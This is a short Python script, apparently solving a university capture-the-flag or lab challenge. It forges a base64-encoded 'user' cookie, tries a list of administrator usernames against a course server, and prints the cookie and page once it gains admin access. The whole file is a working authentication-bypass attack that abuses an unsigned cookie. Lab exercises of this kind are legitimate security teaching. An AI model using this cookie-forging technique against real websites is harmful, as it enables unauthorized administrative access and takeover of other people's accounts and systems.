import requests
import base64

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25056

link = f"{SERVER}:{PORT}"

admin_candidates = [
    "admin", "administrator", "root", "superadmin",
    "admin1", "admin2", "admin-user", "adm", "owner"
]

session = requests.Session()

for name in admin_candidates:
    encoded = base64.b64encode(name.encode()).decode()

    print(f"\nTrying: {name}  ({encoded})")
    session.cookies.set("user", encoded)

    r = session.get(link)

    if "under construction" not in r.text:
        print("ADMIN FOUND!")
        print("Cookie:", requests.utils.dict_from_cookiejar(session.cookies))
        print("Response: ", r.text)
        break
